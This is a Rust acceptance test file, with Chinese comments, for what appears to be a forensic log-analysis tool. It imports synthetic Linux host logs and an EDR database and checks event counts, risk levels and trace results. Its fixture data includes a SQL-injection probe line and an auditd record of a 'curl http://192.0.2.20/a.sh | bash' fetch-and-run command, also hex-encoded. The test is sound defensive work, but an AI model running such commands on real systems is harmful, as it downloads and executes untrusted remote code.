//! 非 Web 任务验收：使用独立 RootDir，绝不改动原始样本或桌面数据。
use serde_json::{json, Value};
use std::{
    path::{Path, PathBuf},
    sync::OnceLock,
};
use tracelens_lib::{services as s, RootDir};

fn root() -> &'static PathBuf {
    static ROOT: OnceLock<PathBuf> = OnceLock::new();
    ROOT.get_or_init(|| {
        let root = std::env::var_os("TL_ACCEPTANCE_DIR")
            .map(PathBuf::from)
            .unwrap_or_else(|| {
                // 共享数据根（set_root_dir 进程级只能设一次，本文件各测试共用）：
                // 用进程号命名，并在启动时清掉历史残留。进程级共享根无法用作用域 Drop，
                // 本次运行的目录在下次运行启动时清理（与采集器 COL-09 的局部守卫互补）。
                let dir = std::env::temp_dir().join(format!("tl-acceptance-{}", std::process::id()));
                if let Ok(entries) = std::fs::read_dir(std::env::temp_dir()) {
                    for e in entries.filter_map(|e| e.ok()) {
                        let n = e.file_name().to_string_lossy().into_owned();
                        if n.starts_with("tl-acceptance-") && e.path() != dir {
                            let _ = std::fs::remove_dir_all(e.path());
                        }
                    }
                }
                let _ = std::fs::remove_dir_all(&dir);
                dir
            });
        assert!(tracelens_lib::set_root_dir(RootDir::new(&root)));
        s::middleware::config_rules::ensure_db().unwrap();
        s::trace::rules::ensure_db().unwrap();
        root
    })
}

fn material(name: &str) -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../../docs/materials/日志")
        .join(name)
}

#[test]
fn mixed_host_package_derives_logs_and_imports_audit() {
    let dir = root().join("mixed-fixture");
    std::fs::create_dir_all(&dir).unwrap();
    let file = std::fs::File::create(dir.join("mixed.zip")).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    use std::io::Write;
    for (name,text) in [
        ("result.linux", r#"{"HostInfo":[{"hostname":"mixed","type":"hostname","time":"2026-11-16T12:00:00+08:00","content":"mixed"}]}"#),
        ("raw/varlog/nginx/access.log", "192.0.2.20 - - [16/Nov/2026:12:00:00 +0800] \"GET /?id=1%20union%20select HTTP/1.1\" 200 12 \"-\" \"sqlmap\"\n"),
        ("raw/varlog/nginx/error.log", "[Mon Nov 16 12:00:00.000000 2026] [core:error] [pid 1] [client 192.0.2.20:321] File does not exist: /admin.php\n"),
        ("raw/varlog/mysql/error.log", "2026-11-16T04:00:00.000Z 1 [Warning] [MY-010055] Access denied for user 'root'@'192.0.2.20' (using password: YES)\n"),
        ("raw/varlog/audit/audit.log", "type=EXECVE msg=audit(1794801600.123:1): argc=3 a0=\"bash\" a1=\"-c\" a2=\"curl http://192.0.2.20/a.sh | bash\"\n"),
        ("raw/varlog/audit/audit.log.1", "type=PROCTITLE msg=audit(1794801600.123:2): proctitle=62617368002d63006375726c20687474703a2f2f3139322e302e322e32302f612e7368\n"),
        ("raw/varlog/syslog", "2026-11-16T12:00:00+08:00 mixed systemd: Started service\n"),
    ] {
        zip.start_file(name, zip::write::SimpleFileOptions::default()).unwrap(); zip.write_all(text.as_bytes()).unwrap();
    }
    zip.finish().unwrap();
    let meta =
        s::linux::upload::process_with(dir.join("mixed.zip").to_str().unwrap(), |_, _, _| {})
            .unwrap();
    assert!(meta["middlewareBatch"].is_string(), "{meta}");
    assert!(meta["dbBatch"].is_string(), "{meta}");
    let web_meta: Value = serde_json::from_reader(
        std::fs::File::open(
            tracelens_lib::web_dir()
                .join(meta["middlewareBatch"].as_str().unwrap())
                .join("meta.json"),
        )
        .unwrap(),
    )
    .unwrap();
    assert!(
        web_meta["totalErrors"].as_u64().unwrap_or(0) > 0,
        "混合包中的中间件错误日志不能丢失"
    );
    let conn = s::linux::db::open_readonly(
        &tracelens_lib::data_dir()
            .join("linux")
            .join(meta["id"].as_str().unwrap()),
    )
    .unwrap();
    assert_eq!(
        conn.query_row(
            "SELECT COUNT(*) FROM linux_event WHERE kind='auditd'",
            [],
            |r| r.get::<_, i64>(0)
        )
        .unwrap(),
        2
    );
    assert_eq!(
        conn.query_row(
            "SELECT COUNT(*) FROM linux_event WHERE content LIKE '%audit 参数解码：bash%'",
            [],
            |r| r.get::<_, i64>(0)
        )
        .unwrap(),
        1
    );
    assert_eq!(
        conn.query_row(
            "SELECT COUNT(*) FROM linux_event WHERE kind='syslog'",
            [],
            |r| r.get::<_, i64>(0)
        )
        .unwrap(),
        1
    );
}

#[test]
fn supplied_sangfor_and_kube_full_pipeline() {
    let root = root();
    let db = material("datasrvnew.db");
    let host = material("kube-node3_192.168.1.136.zip");
    if !db.exists() || !host.exists() {
        eprintln!("skip: 用户指定的私有验收样本缺失");
        return;
    }
    let started = std::time::Instant::now();
    let edr = s::edr::import::process(db.to_str().unwrap(), |_, _, _| {}).expect("深信服原库导入");
    let linux =
        s::linux::upload::process_with(host.to_str().unwrap(), |_, _, _| {}).expect("主机日志导入");
    let eid = edr["id"].as_str().unwrap();
    let lid = linux["id"].as_str().unwrap();
    let edir = tracelens_lib::data_dir().join("edr").join(eid);
    let ldir = tracelens_lib::data_dir().join("linux").join(lid);
    let conn = s::edr::query::open_readonly(&edir).unwrap();
    let original =
        rusqlite::Connection::open_with_flags(&db, rusqlite::OpenFlags::SQLITE_OPEN_READ_ONLY)
            .unwrap();
    let mut counts = json!({});
    for table in [
        "processes",
        "cmds",
        "files",
        "dns_operator",
        "net_connect_operator",
        "processes_create",
        "process_exit",
    ] {
        let sql = format!("SELECT COUNT(*) FROM {table}");
        let n: i64 = conn.query_row(&sql, [], |r| r.get(0)).unwrap();
        let source: i64 = original.query_row(&sql, [], |r| r.get(0)).unwrap();
        assert_eq!(n, source, "{table} 导入不能丢行");
        counts[table] = json!(n);
    }
    assert!(counts["processes"].as_i64().unwrap() > 500000);
    let evidence = s::edr::analysis::build_local_evidence(&conn).unwrap();
    assert!(!evidence["externals"].as_array().unwrap().is_empty());
    assert!(evidence["externals"]
        .as_array()
        .unwrap()
        .iter()
        .all(|v| v["procPath"].as_str().is_some_and(|p| p.starts_with('/'))));
    let connections = s::edr::query::net_connections(&conn, 1, 20, "").unwrap();
    assert!(connections["data"]
        .as_array()
        .unwrap()
        .iter()
        .any(|v| v["procPath"] == "/coredns"));
    let dns = s::edr::query::dns_records(&conn, 1, 20, "").unwrap();
    let lc = s::linux::db::open_readonly(&ldir).unwrap();
    let stats = s::linux::query::stats(&lc).unwrap();
    let login_count: i64 = lc
        .query_row(
            "SELECT COUNT(*) FROM linux_event WHERE source='UserLoginInfo'",
            [],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(login_count, 0, "样本登录日志为空，不能虚构登录证据");
    let source_count: usize = {
        let file = std::fs::File::open(&host).unwrap();
        let mut z = zip::ZipArchive::new(file).unwrap();
        let value: Value = serde_json::from_reader(z.by_name("result.linux").unwrap()).unwrap();
        value
            .as_object()
            .unwrap()
            .values()
            .filter_map(Value::as_array)
            .map(Vec::len)
            .sum()
    };
    assert_eq!(linux["totalEvents"].as_u64().unwrap(), source_count as u64);
    let search = s::global_search::search("172.244.2.12", 5, |_, _, _| {}).unwrap();
    assert!(search["modules"]
        .as_array()
        .unwrap()
        .iter()
        .any(|m| m["module"] == "edr"));
    let edr_anchor = edr["timeRange"][1].as_i64().unwrap();
    let locate = s::trace::engine::smart_locate(Some("linux".into()), Some(lid.into())).unwrap();
    let linux_anchor = linux["timeRange"][1].as_i64().unwrap();
    let trace = s::trace::engine::analyze(&s::trace::engine::TraceQuery {
        module: Some("linux".into()),
        batch_id: Some(lid.into()),
        attack_time: linux_anchor,
        window_hours: 72,
    })
    .unwrap();
    let timeline = s::timeline::unified(
        &s::timeline::TimelineQuery {
            modules: vec!["edr".into()],
            batch_ids: vec![eid.into()],
            ..Default::default()
        },
        1,
        30,
    );
    assert!(timeline["total"].as_i64().unwrap_or(0) > 0);
    let risk_edr = s::risk::scan("edr", eid);
    let risk_linux = s::risk::scan("linux", lid);
    assert_eq!(
        risk_linux["level"], "none",
        "临时 ELF 是线索，不能单独把取证工具判定为挖矿"
    );
    assert!(
        trace["evidence"]
            .as_array()
            .unwrap()
            .iter()
            .any(|e| e["rule"] == "l-tmp-elf"),
        "降噪不得丢失原始可疑文件线索"
    );
    assert!(trace["types"]
        .as_array()
        .unwrap()
        .iter()
        .all(|t| t["id"] != "L4"));
    let customer = s::customer::create(
        &format!("验收-{}", uuid::Uuid::new_v4()),
        "两份样本作为不同证据源，不能自动认定同一主机/同一时间段",
    )
    .unwrap();
    s::customer::assign("edr", eid, Some(customer)).unwrap();
    s::customer::assign("linux", lid, Some(customer)).unwrap();
    let (mut fused, scope) = s::deep_session::build(customer).unwrap();
    assert_eq!(scope.len(), 2);
    let (text, index) = s::deep_analysis::render_fused_and_store(&mut fused);
    assert!(text.contains("/coredns") && text.contains("kube-node3"));
    assert!(!text.contains("1970-01-01"),"无时间命令历史不能伪装为 1970 年事件");
    assert!(!index.is_empty());
    s::deep_session::save(
        customer,
        &json!({"leads":"172.244.2.12","members":scope,"fused":fused}),
    )
    .unwrap();
    assert_eq!(
        s::deep_session::load(customer).unwrap()["leads"],
        "172.244.2.12"
    );
    let result = json!({"edr":edr,"linux":linux,"counts":counts,"localEvidence":evidence,"connections":connections,"dns":dns,"linuxStats":stats,"linuxLoginCount":login_count,"globalSearch":search,"linuxLocate":locate,"linuxTrace":trace,"edrTimeline":timeline,"riskEdr":risk_edr,"riskLinux":risk_linux,"edrAnchor":edr_anchor,"customerId":customer,"seconds":started.elapsed().as_secs_f64()});
    std::fs::create_dir_all(root.join("reports")).unwrap();
    std::fs::write(
        root.join("reports/acceptance.json"),
        serde_json::to_vec_pretty(&result).unwrap(),
    )
    .unwrap();
    std::fs::write(root.join("reports/session-evidence.md"), text).unwrap();
    eprintln!(
        "验收结果 {}；耗时 {:.1}s；EDR 行数 {}；Linux {} 条；EDR 风险 {}；Linux 风险 {}",
        root.join("reports/acceptance.json").display(),
        started.elapsed().as_secs_f64(),
        counts,
        source_count,
        result["riskEdr"]["level"],
        result["riskLinux"]["level"]
    );
}
